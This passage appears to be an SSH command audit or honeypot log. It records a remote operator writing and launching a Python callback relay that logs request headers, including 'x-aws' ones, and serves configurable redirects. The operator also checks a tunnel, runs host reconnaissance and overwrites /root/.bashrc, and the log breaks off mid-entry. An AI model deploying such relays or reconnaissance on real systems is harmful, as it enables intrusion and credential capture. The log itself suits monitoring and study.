openssl req -x509 -newkey rsa:2048 -keyout /tmp/r92823.key -out /tmp/r92823.pem -days 5 -nodes -subj /CN=relay92823 >/tmp/o1 2>&1; pkill -f relay_tls; sleep 1; nohup python3 /tmp/relay_tls.py >/tmp/relay.out 2>&1 & sleep 2; (ss -ltn; echo rc1=$?; echo ---OUT---; cat /tmp/relay.out; echo ---CERT---; ls -la /tmp/r92823.pem) > /tmp/res.txt 2>&1
```

### 296. `[2026-12-14 14:57:37 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
base64 -w0 /tmp/res.txt
```

### 297. `[2026-12-14 14:57:48 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cat /tmp/res.txt 2>&1 | base64 -w0
```

### 298. `[2026-12-14 14:57:57 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo A92824; id; echo B92824
```

### 299. `[2026-12-14 14:58:08 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo hello92823 | base64 -w0
```

### 300. `[2026-12-14 14:58:10 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cat /tmp/res.txt
```

### 301. `[2026-12-14 14:58:11 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo A; ls /tmp | head; echo B; cat /etc/nginx/nginx.conf | head -30; echo C
```

### 302. `[2026-12-14 14:58:23 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
bash -c "echo hello92823 | base64 -w0"
```

### 303. `[2026-12-14 14:58:25 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
sh -c "id"
```

### 304. `[2026-12-14 14:58:29 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
openout=$(ls /etc/hostname); echo "R[$openout]"; t=$(id -un); echo "U[$t]"
```

### 305. `[2026-12-14 14:58:36 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo hello
```

### 306. `[2026-12-14 14:58:50 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo hi; echo line2; uname -n
```

### 307. `[2026-12-14 14:58:53 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls /tmp | tail
```

### 308. `[2026-12-14 14:58:58 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo O; (ss -ltn) 2>&1 | grep -c LISTEN; echo C
```

### 309. `[2026-12-14 14:59:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo aW1wb3J0IGpzb24sc3lzLHRpbWUsdXJsbGliLnBhcnNlLHNzbApmcm9tIGh0dHAuc2VydmVyIGltcG9ydCBCYXNlSFRUUFJlcXVlc3RIYW5kbGVyLCBUaHJlYWRpbmdIVFRQU2VydmVyCkNGRz0nL3RtcC9wYXlsb2FkOTI4MjMuanNvbic7IExPRz0nL3RtcC9vb2I5MjgyMy5sb2cnCmRlZiBsb2cocyk6CiAgICB0cnk6IG9wZW4oTE9HLCdhJykud3JpdGUoc3RyKHMpKydcbicpCiAgICBleGNlcHQ6IHBhc3MKY2xhc3MgSChCYXNlSFRUUFJlcXVlc3RIYW5kbGVyKToKICAgIHByb3RvY29sX3ZlcnNpb249J0hUVFAvMS4xJzsgdGltZW91dD0yNQogICAgZGVmIGxvZ19tZXNzYWdlKHNlbGYsKmEpOiBwYXNzCiAgICBkZWYgX2JvZHkoc2VsZik6CiAgICAgICAgbj1pbnQoc2VsZi5oZWFkZXJzLmdldCgnQ29udGVudC1MZW5ndGgnKSBvciAwKQogICAgICAgIHJldHVybiBzZWxmLnJmaWxlLnJlYWQobikgaWYgbj4wIGVsc2UgYicnCiAgICBkZWYgX3NlbmQoc2VsZixjb2RlLGJvZHk9YicnLGN0eXBlPSdhcHBsaWNhdGlvbi9qc29uJyxleHRyYT1Ob25lKToKICAgICAgICBzZWxmLnNlbmRfcmVzcG9uc2UoY29kZSk7IHNlbGYuc2VuZF9oZWFkZXIoJ0NvbnRlbnQtVHlwZScsY3R5cGUpCiAgICAgICAgc2VsZi5zZW5kX2hlYWRlcignQ29udGVudC1MZW5ndGgnLHN0cihsZW4oYm9keSkpKQogICAgICAgIGZvciBrLHYgaW4gKGV4dHJhIG9yIHt9KS5pdGVtcygpOiBzZWxmLnNlbmRfaGVhZGVyKGssdikKICAgICAgICBzZWxmLmVuZF9oZWFkZXJzKCkKICAgICAgICBpZiBib2R5OiBzZWxmLndmaWxlLndyaXRlKGJvZHkpCiAgICBkZWYgaGFuZGxlX2FueShzZWxmLG0pOgogICAgICAgIHRyeTogYj1zZWxmLl9ib2R5KCkKICAgICAgICBleGNlcHQ6IGI9YicnCiAgICAgICAgbG9nKCc9PT0gJXMgJXMgQj0lZCBIPSVzJyUobSxzZWxmLnBhdGgsbGVuKGIpLGpzb24uZHVtcHMoe2s6diBmb3Igayx2IGluIHNlbGYuaGVhZGVycy5pdGVtcygpIGlmIGsubG93ZXIoKS5zdGFydHN3aXRoKCd4LWF3cycpfSkpKQogICAgICAgIHRyeTogY2ZnPWpzb24ubG9hZChvcGVuKENGRykpCiAgICAgICAgZXhjZXB0OiBjZmc9e30KICAgICAgICBjb2RlPScnCiAgICAgICAgdHJ5OiBjb2RlPSh1cmxsaWI
```
**Base64 自动解码：**
```bash
import json,sys,time,urllib.parse,ssl
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
CFG='/tmp/payload92823.json'; LOG='/tmp/oob92823.log'
def log(s):
    try: open(LOG,'a').write(str(s)+'\n')
    except: pass
class H(BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'; timeout=25
    def log_message(self,*a): pass
    def _body(self):
        n=int(self.headers.get('Cont
```

### 310. `[2026-12-14 15:00:15 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo aW1wb3J0IGpzb24sc3lzLHRpbWUsdXJsbGliLnBhcnNlLHNzbApmcm9tIGh0dHAuc2VydmVyIGltcG9ydCBCYXNlSFRUUFJlcXVlc3RIYW5kbGVyLCBUaHJlYWRpbmdIVFRQU2VydmVyCkNGRz0nL3RtcC9wYXlsb2FkOTI4MjMuanNvbic7IExPRz0nL3RtcC9vb2I5MjgyMy5sb2cnCmRlZiBsb2cocyk6CiAgICB0cnk6IG9wZW4oTE9HLCdhJykud3JpdGUoc3RyKHMpKydcbicpCiAgICBleGNlcHQ6IHBhc3MKY2xhc3MgSChCYXNlSFRUUFJlcXVlc3RIYW5kbGVyKToKICAgIHByb3RvY29sX3ZlcnNpb249J0hUVFAvMS4xJzsgdGltZW91dD0yNQogICAgZGVmIGxvZ19tZXNzYWdlKHNlbGYsKmEpOiBwYXNzCiAgICBkZWYgX2JvZHkoc2VsZik6CiAgICAgICAgbj1pbnQoc2VsZi5oZWFkZXJzLmdldCgnQ29udGVudC1MZW5ndGgnKSBvciAwKQogICAgICAgIHJldHVybiBzZWxmLnJmaWxlLnJlYWQobikgaWYgbj4wIGVsc2UgYicnCiAgICBkZWYgX3NlbmQoc2VsZixjb2RlLGJvZHk9YicnLGN0eXBlPSdhcHBsaWNhdGlvbi9qc29uJyxleHRyYT1Ob25lKToKICAgICAgICBzZWxmLnNlbmRfcmVzcG9uc2UoY29kZSk7IHNlbGYuc2VuZF9oZWFkZXIoJ0NvbnRlbnQtVHlwZScsY3R5cGUpCiAgICAgICAgc2VsZi5zZW5kX2hlYWRlcignQ29udGVudC1MZW5ndGgnLHN0cihsZW4oYm9keSkpKQogICAgICAgIGZvciBrLHYgaW4gKGV4dHJhIG9yIHt9KS5pdGVtcygpOiBzZWxmLnNlbmRfaGVhZGVyKGssdikKICAgICAgICBzZWxmLmVuZF9oZWFkZXJzKCkKICAgICAgICBpZiBib2R5OiBzZWxmLndmaWxlLndyaXRlKGJvZHkpCiAgICBkZWYgaGFuZGxlX2FueShzZWxmLG0pOgogICAgICAgIHRyeTogYj1zZWxmLl9ib2R5KCkKICAgICAgICBleGNlcHQ6IGI9YicnCiAgICAgICAgbG9nKCc9PT0gJXMgJXMgQj0lZCBIPSVzJyUobSxzZWxmLnBhdGgsbGVuKGIpLGpzb24uZHVtcHMoe2s6diBmb3Igayx2IGluIHNlbGYuaGVhZGVycy5pdGVtcygpIGlmIGsubG93ZXIoKS5zdGFydHN3aXRoKCd4LWF3cycpfSkpKQogICAgICAgIHRyeTogY2ZnPWpzb24ubG9hZChvcGVuKENGRykpCiAgICAgICAgZXhjZXB0OiBjZmc9e30KICAgICAgICBjb2RlPScnCiAgICAgICAgdHJ5OiBjb2RlPSh1cmxsaWI
```
**Base64 自动解码：**
```bash
import json,sys,time,urllib.parse,ssl
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
CFG='/tmp/payload92823.json'; LOG='/tmp/oob92823.log'
def log(s):
    try: open(LOG,'a').write(str(s)+'\n')
    except: pass
class H(BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'; timeout=25
    def log_message(self,*a): pass
    def _body(self):
        n=int(self.headers.get('Cont
```

### 311. `[2026-12-14 15:00:17 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
base64 -d /tmp/r.b64 > /tmp/relay_tls.py
```

### 312. `[2026-12-14 15:00:20 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
wc -c /tmp/relay_tls.py
```

### 313. `[2026-12-14 15:00:22 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -c 'print(open("/tmp/relay_tls.py").read()[:40])'
```

### 314. `[2026-12-14 15:00:35 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo probe123
```

### 315. `[2026-12-14 15:00:39 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
wc -c /tmp/r.b64
```

### 316. `[2026-12-14 15:00:40 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
hostname; echo SEP; which ssh python3; echo SEP; python3 -c "print(12345)"; echo SEP; ls /root | head -3
```

### 317. `[2026-12-14 15:00:42 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
hostname; echo SEP; which ssh python3; echo SEP; python3 -c "print(12345)"; echo SEP; ls /root | head -3
```

### 318. `[2026-12-14 15:00:56 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ps aux | grep -E "python3|ssh " | grep -v grep | head; echo DSMARK
```

### 319. `[2026-12-14 15:01:10 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
id; echo done; ls /tmp/relay_tls.py
```

### 320. `[2026-12-14 15:01:17 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
set -e
mkdir -p /opt/r92824
cat > /opt/r92824/relay_pub.py <<'RELAYEOF'
import os, json, time, urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
CFG='/tmp/payload.json'; LOG='/tmp/oob_relay.log'
def log(s):
    try:
        with open(LOG,'a') as f: f.write(str(s)+'\n')
    except Exception: pass
class H(BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'
    timeout=20
    def log_message(self,*a): pass
    def _body(self):
        n=int(self.headers.get('Content-Length') or 0)
        return self.rfile.read(n) if n>0 else b''
    def _send(self,code,body=b'',ctype='application/json',extra=None):
        self.send_response(code)
        self.send_header('Content-Type',ctype)
        self.send_header('Content-Length',str(len(body)))
        for k,v in (extra or {}).items(): self.send_header(k,v)
        self.end_headers()
        if body: self.wfile.write(body)
    def handle_any(self,m):
        try: b=self._body()
        except Exception: b=b''
        log('=== %s %s from %s t=%s B=%d'%(m,self.path,self.client_address[0],time.strftime('%H:%M:%S'),len(b)))
        try: cfg=json.load(open(CFG))
        except Exception: cfg={}
        path=self.path.split('?')[0]
        code=''
        try:
            q=urllib.parse.parse_qs(b.decode('utf-8','replace'))
            code=(q.get('code') or [''])[0]
        except Exception: pass
        if not code:
            try: code=(urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query).get('co
```

### 321. `[2026-12-14 15:01:21 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo PATH=$PATH; echo ---; type cat wc ls ss python3 2>&1; echo ---; alias 2>&1 | head -40
```

### 322. `[2026-12-14 15:01:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls -la /opt/r92824/; echo SEP; ss -ltn | grep 18888; echo SEP; cat /tmp/payload.json; echo SEP; cat /opt/r92824/tun.log 2>/dev/null | tail -5
```

### 323. `[2026-12-14 15:01:32 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
/usr/bin/wc -c /tmp/r.b64; /bin/cat /tmp/start.rc 2>&1; /usr/bin/python3 --version
```

### 324. `[2026-12-14 15:01:45 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo shell=$$; echo zero=$0; echo bin=$SHELL
```

### 325. `[2026-12-14 15:01:47 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
/bin/ls -la /tmp | /usr/bin/head -5
```

### 326. `[2026-12-14 15:01:50 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
pwd; /bin/ls
```

### 327. `[2026-12-14 15:01:56 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
mkdir -p /root/r92824
cat > /root/r92824/relay_pub.py <<'RELAYEOF'
import os, json, time, urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
CFG='/tmp/payload.json'; LOG='/tmp/oob_relay.log'
def log(s):
    try:
        with open(LOG,'a') as f: f.write(str(s)+'\n')
    except Exception: pass
class H(BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'
    timeout=20
    def log_message(self,*a): pass
    def _body(self):
        n=int(self.headers.get('Content-Length') or 0)
        return self.rfile.read(n) if n>0 else b''
    def _send(self,code,body=b'',ctype='application/json',extra=None):
        self.send_response(code)
        self.send_header('Content-Type',ctype)
        self.send_header('Content-Length',str(len(body)))
        for k,v in (extra or {}).items(): self.send_header(k,v)
        self.end_headers()
        if body: self.wfile.write(body)
    def handle_any(self,m):
        try: b=self._body()
        except Exception: b=b''
        log('=== %s %s from %s t=%s B=%d'%(m,self.path,self.client_address[0],time.strftime('%H:%M:%S'),len(b)))
        try: cfg=json.load(open(CFG))
        except Exception: cfg={}
        path=self.path.split('?')[0]
        code=''
        try:
            q=urllib.parse.parse_qs(b.decode('utf-8','replace'))
            code=(q.get('code') or [''])[0]
        except Exception: pass
        if not code:
            try: code=(urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query).get('code') 
```

### 328. `[2026-12-14 15:02:00 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
. /etc/profile 2>/dev/null; echo shell=$$; cat /etc/profile.d/*.sh 2>/dev/null | head -40
```

### 329. `[2026-12-14 15:02:02 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls -la /tmp
```

### 330. `[2026-12-14 15:02:08 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ss -ltn | grep 18888; echo SEP; cat /root/r92824/tun.log 2>/dev/null | grep -oE "[a-z0-9]+\.lhr\.life" | head -2; echo SEP
```

### 331. `[2026-12-14 15:02:15 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cp /etc/skel/.bashrc /root/.bashrc 2>/dev/null; cp /etc/skel/.profile /root/.profile 2>/dev/null; printf "PS1=\"\$\"\n" > /root/.bashrc; cat /root/.bashrc
```

### 332. `[2026-12-14 15:02:18 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "$PATH"
```

### 333. `[2026-12-14 15:02:21 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls -la /root/r92824/; echo X; cat /root/r92824/relay.log 2>&1; echo X2; cat /root/r92824/tun.log 2>&1|tail -8
```

### 334. `[2026-12-14 15:02:29 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cat > /tmp/x92823.txt; echo wrote; cat /tmp/x92823.txt
```

### 335. `[2026-12-14 15:02:45 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
for f in /root/.bashrc /root/.profile /root/.bash_profile /root/.bash_login; do echo "## $f"; cat "$f" 2>/dev/null; done
```

### 336. `[2026-12-14 15:02:58 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
env
```

### 337. `[2026-12-14 15:03:04 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cat > /tmp/r92824.py <<'RELAYEOF'
import os, json, time, urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
CFG='/tmp/payload.json'; LOG='/tmp/oob_relay.log'
def log(s):
    try:
        with open(LOG,'a') as f: f.write(str(s)+'\n')
    except Exception: pass
class H(BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'
    timeout=20
    def log_message(self,*a): pass
    def _body(self):
        n=int(self.headers.get('Content-Length') or 0)
        return self.rfile.read(n) if n>0 else b''
    def _send(self,code,body=b'',ctype='application/json',extra=None):
        self.send_response(code)
        self.send_header('Content-Type',ctype)
        self.send_header('Content-Length',str(len(body)))
        for k,v in (extra or {}).items(): self.send_header(k,v)
        self.end_headers()
        if body: self.wfile.write(body)
    def handle_any(self,m):
        try: b=self._body()
        except Exception: b=b''
        log('=== %s %s from %s t=%s B=%d'%(m,self.path,self.client_address[0],time.strftime('%H:%M:%S'),len(b)))
        try: cfg=json.load(open(CFG))
        except Exception: cfg={}
        path=self.path.split('?')[0]
        code=''
        try:
            q=urllib.parse.parse_qs(b.decode('utf-8','replace'))
            code=(q.get('code') or [''])[0]
        except Exception: pass
        if not code:
            try: code=(urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query).get('code') or [''])[0]
            except Ex
```

### 338. `[2026-12-14 15:03:11 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
whoami
```

### 339. `[2026-12-14 15:03:16 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
pwd
```

### 340. `[2026-12-14 15:03:18 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
uname
```

### 341. `[2026-12-14 15:03:22 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
date
```

### 342. `[2026-12-14 15:03:25 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls
```

### 343. `[2026-12-14 15:03:27 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo AA; /usr/bin/python3 -V; echo BB
```

### 344. `[2026-12-14 15:03:27 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
free
```

### 345. `[2026-12-14 15:03:29 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
df
```

### 346. `[2026-12-14 15:03:41 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
rm -f /tmp/r92824.py.b64
```

### 347. `[2026-12-14 15:03:43 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n 'aW1wb3J0IG9zLCBqc29uLCB0aW1lLCB1cmxsaWIucGFyc2UKZnJvbSBodHRwLnNlcnZlciBpbXBvcnQgQmFzZUhUVFBSZXF1ZXN0SGFuZGxlciwgVGhyZWFkaW5nSFRUUFNlcnZlcgpDRkc9Jy90bXAvcGF5bG9hZC5qc29uJzsgTE9HPScvdG1wL29vYl9yZWxheS5sb2cnCmRlZiBsb2cocyk6CiAgICB0cnk6CiAgICAgICAgd2l0aCBvcGVuKExPRywnYScpIGFzIGY6IGYud3JpdGUoc3RyKHMpKydcbicpCiAgICBleGNlcHQgRXhjZXB0aW9uOiBwYXNzCmNsYXNzIEgoQmFzZUhUVFBSZXF1ZXN0SGFuZGxlcik6CiAgICBwcm90b2NvbF92ZXJzaW9uPSdIVFRQLzEuMScKICAgIHRpbWVvdXQ9MjAKICAgIGRlZiBsb2dfbWVzc2FnZShzZWxmLCphKTogcGFzcwogICAgZGVmIF9ib2R5KHNlbGYpOgogICAgICAgIG49aW50KHNlbGYuaGVhZGVycy5nZXQoJ0NvbnRlbnQtTGVuZ3RoJykgb3IgMCkKICAg' >> /tmp/r92824.py.b64
```
**Base64 自动解码：**
```bash
import os, json, time, urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
CFG='/tmp/payload.json'; LOG='/tmp/oob_relay.log'
def log(s):
    try:
        with open(LOG,'a') as f: f.write(str(s)+'\n')
    except Exception: pass
class H(BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'
    timeout=20
    def log_message(self,*a): pass
    def _body(self):
        
```

### 348. `[2026-12-14 15:03:45 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n 'ICAgICByZXR1cm4gc2VsZi5yZmlsZS5yZWFkKG4pIGlmIG4+MCBlbHNlIGInJwogICAgZGVmIF9zZW5kKHNlbGYsY29kZSxib2R5PWInJyxjdHlwZT0nYXBwbGljYXRpb24vanNvbicsZXh0cmE9Tm9uZSk6CiAgICAgICAgc2VsZi5zZW5kX3Jlc3BvbnNlKGNvZGUpCiAgICAgICAgc2VsZi5zZW5kX2hlYWRlcignQ29udGVudC1UeXBlJyxjdHlwZSkKICAgICAgICBzZWxmLnNlbmRfaGVhZGVyKCdDb250ZW50LUxlbmd0aCcsc3RyKGxlbihib2R5KSkpCiAgICAgICAgZm9yIGssdiBpbiAoZXh0cmEgb3Ige30pLml0ZW1zKCk6IHNlbGYuc2VuZF9oZWFkZXIoayx2KQogICAgICAgIHNlbGYuZW5kX2hlYWRlcnMoKQogICAgICAgIGlmIGJvZHk6IHNlbGYud2ZpbGUud3JpdGUoYm9keSkKICAgIGRlZiBoYW5kbGVfYW55KHNlbGYsbSk6CiAgICAgICAgdHJ5OiBiPXNlbGYuX2JvZHkoKQogICAgICAg' >> /tmp/r92824.py.b64
```
**Base64 自动解码：**
```bash
return self.rfile.read(n) if n>0 else b''
    def _send(self,code,body=b'',ctype='application/json',extra=None):
        self.send_response(code)
        self.send_header('Content-Type',ctype)
        self.send_header('Content-Length',str(len(body)))
        for k,v in (extra or {}).items(): self.send_header(k,v)
        self.end_headers()
        if body: self.wfile.write(body)
    def handle_any
```

### 349. `[2026-12-14 15:03:47 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n 'IGV4Y2VwdCBFeGNlcHRpb246IGI9YicnCiAgICAgICAgbG9nKCc9PT0gJXMgJXMgZnJvbSAlcyB0PSVzIEI9JWQnJShtLHNlbGYucGF0aCxzZWxmLmNsaWVudF9hZGRyZXNzWzBdLHRpbWUuc3RyZnRpbWUoJyVIOiVNOiVTJyksbGVuKGIpKSkKICAgICAgICB0cnk6IGNmZz1qc29uLmxvYWQob3BlbihDRkcpKQogICAgICAgIGV4Y2VwdCBFeGNlcHRpb246IGNmZz17fQogICAgICAgIHBhdGg9c2VsZi5wYXRoLnNwbGl0KCc/JylbMF0KICAgICAgICBjb2RlPScnCiAgICAgICAgdHJ5OgogICAgICAgICAgICBxPXVybGxpYi5wYXJzZS5wYXJzZV9xcyhiLmRlY29kZSgndXRmLTgnLCdyZXBsYWNlJykpCiAgICAgICAgICAgIGNvZGU9KHEuZ2V0KCdjb2RlJykgb3IgWycnXSlbMF0KICAgICAgICBleGNlcHQgRXhjZXB0aW9uOiBwYXNzCiAgICAgICAgaWYgbm90IGNvZGU6CiAgICAgICAgICAgIHRy' >> /tmp/r92824.py.b64
```
**Base64 自动解码：**
```bash
except Exception: b=b''
        log('=== %s %s from %s t=%s B=%d'%(m,self.path,self.client_address[0],time.strftime('%H:%M:%S'),len(b)))
        try: cfg=json.load(open(CFG))
        except Exception: cfg={}
        path=self.path.split('?')[0]
        code=''
        try:
            q=urllib.parse.parse_qs(b.decode('utf-8','replace'))
            code=(q.get('code') or [''])[0]
        except Ex
```

### 350. `[2026-12-14 15:03:49 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n 'eTogY29kZT0odXJsbGliLnBhcnNlLnBhcnNlX3FzKHVybGxpYi5wYXJzZS51cmxwYXJzZShzZWxmLnBhdGgpLnF1ZXJ5KS5nZXQoJ2NvZGUnKSBvciBbJyddKVswXQogICAgICAgICAgICBleGNlcHQgRXhjZXB0aW9uOiBwYXNzCiAgICAgICAgZW50cnk9KGNmZy5nZXQoY29kZSkgaWYgaXNpbnN0YW5jZShjZmcsZGljdCkgZWxzZSBOb25lKQogICAgICAgIGlmIGVudHJ5IGlzIE5vbmU6CiAgICAgICAgICAgIGVudHJ5PWNmZy5nZXQoJ2RlZmF1bHQnKSBpZiBpc2luc3RhbmNlKGNmZyxkaWN0KSBlbHNlIE5vbmUKICAgICAgICBpZiBlbnRyeSBhbmQgZW50cnkuZ2V0KCdzdGF0dXMnKToKICAgICAgICAgICAgY29kZV9uPWludChlbnRyeVsnc3RhdHVzJ10pOyBsb2M9ZW50cnkuZ2V0KCdsb2NhdGlvbicpCiAgICAgICAgICAgIGV4dHJhPXt9CiAgICAgICAgICAgIGlmIGxvYzogZXh0cmFbJ0xv' >> /tmp/r92824.py.b64
```
**Base64 自动解码：**
```bash
y: code=(urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query).get('code') or [''])[0]
            except Exception: pass
        entry=(cfg.get(code) if isinstance(cfg,dict) else None)
        if entry is None:
            entry=cfg.get('default') if isinstance(cfg,dict) else None
        if entry and entry.get('status'):
            code_n=int(entry['status']); loc=entry.get('location')

```

### 351. `[2026-12-14 15:03:51 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -sk -m 5 https://127.0.0.1:443/ -o /tmp/c443.txt; wc -c /tmp/c443.txt
```

### 352. `[2026-12-14 15:03:51 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n 'Y2F0aW9uJ109bG9jCiAgICAgICAgICAgIGxvZygnICA+PiBjb2RlPSVzIHJlZGlyZWN0ICVzICVzJyUoY29kZSxjb2RlX24sbG9jKSkKICAgICAgICAgICAgcmV0dXJuIHNlbGYuX3NlbmQoY29kZV9uLChlbnRyeS5nZXQoJ2JvZHknKSBvciAnJykuZW5jb2RlKCksZW50cnkuZ2V0KCdjdHlwZScsJ2FwcGxpY2F0aW9uL2pzb24nKSxleHRyYSkKICAgICAgICByZXR1cm4gc2VsZi5fc2VuZCgyMDAsanNvbi5kdW1wcyh7Im1lc3NhZ2UiOiJvb2I5MTQ3NiIsInBhdGgiOnNlbGYucGF0aCwibWV0aG9kIjptLCJjb2RlIjpjb2RlfSkuZW5jb2RlKCkpCiAgICBkZWYgZG9fR0VUKHNlbGYpOiBzZWxmLmhhbmRsZV9hbnkoJ0dFVCcpCiAgICBkZWYgZG9fUE9TVChzZWxmKTogc2VsZi5oYW5kbGVfYW55KCdQT1NUJykKICAgIGRlZiBkb19QVVQoc2VsZik6IHNlbGYuaGFuZGxlX2FueSgnUFVUJykKZGVm' >> /tmp/r92824.py.b64
```
**Base64 自动解码：**
```bash
cation']=loc
            log('  >> code=%s redirect %s %s'%(code,code_n,loc))
            return self._send(code_n,(entry.get('body') or '').encode(),entry.get('ctype','application/json'),extra)
        return self._send(200,json.dumps({"message":"oob91476","path":self.path,"method":m,"code":code}).encode())
    def do_GET(self): self.handle_any('GET')
    def do_POST(self): self.handle_any('POST'
```

### 353. `[2026-12-14 15:03:53 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -s -m 5 -o /tmp/ci.txt -w "%{http_code}" https://ipinfo.io/ip
```

### 354. `[2026-12-14 15:03:53 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n 'IG1haW4oKToKICAgIHNydj1UaHJlYWRpbmdIVFRQU2VydmVyKCgnMC4wLjAuMCcsMTg4ODgpLEgpCiAgICBzcnYuZGFlbW9uX3RocmVhZHM9VHJ1ZTsgc3J2LmFsbG93X3JldXNlX2FkZHJlc3M9VHJ1ZQogICAgc3J2LnNlcnZlX2ZvcmV2ZXIoKQppZiBfX25hbWVfXz09J19fbWFpbl9fJzogbWFpbigpCg==' >> /tmp/r92824.py.b64
```
**Base64 自动解码：**
```bash
main():
    srv=ThreadingHTTPServer(('0.0.0.0',18888),H)
    srv.daemon_threads=True; srv.allow_reuse_address=True
    srv.serve_forever()
if __name__=='__main__': main()
```

### 355. `[2026-12-14 15:03:55 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
base64 -d /tmp/r92824.py.b64 > /tmp/r92824.py && rm /tmp/r92824.py.b64 && wc -c /tmp/r92824.py
```

### 356. `[2026-12-14 15:03:58 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "{\"default\":{\"status\":200,\"body\":\"ok\"}}" > /tmp/payload.json; nohup /usr/bin/python3 /tmp/r92824.py > /tmp/r92824.log 2>&1 & sleep 2; cat /tmp/r92824.log; ss -ltn|grep 18888
```

### 357. `[2026-12-14 15:04:38 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n "eyJkZWZhdWx0Ijp7InN0YXR1cyI6MjAwLCJib2R5Ijoib2sifX0K" | base64 -d > /tmp/payload.json; cat /tmp/payload.json
```
**Base64 自动解码：**
```bash
{"default":{"status":200,"body":"ok"}}
```

### 358. `[2026-12-14 15:04:49 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo AA; cat /tmp/payload.json; echo BB
```

### 359. `[2026-12-14 15:05:46 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls -la /tmp/r92824.py; wc -l /tmp/r92824.py; ss -ltn | grep -c LISTEN
```

### 360. `[2026-12-14 15:06:06 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
printf %s eyJkZWZhdWx0Ijp7InN0YXR1cyI6MjAwLCJib2R5Ijoib2sifX0K | base64 --decode > /tmp/payload.json ; echo WROTE
```
**Base64 自动解码：**
```bash
{"default":{"status":200,"body":"ok"}}
```

### 361. `[2026-12-14 15:06:28 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls /tmp/payload.json; wc -c /tmp/payload.json
```

### 362. `[2026-12-14 15:06:39 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
test -f /tmp/r92824.py; echo RC=0; echo "PAYLOAD_EOF"; head -c 40 /tmp/payload.json
```

### 363. `[2026-12-14 15:06:49 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
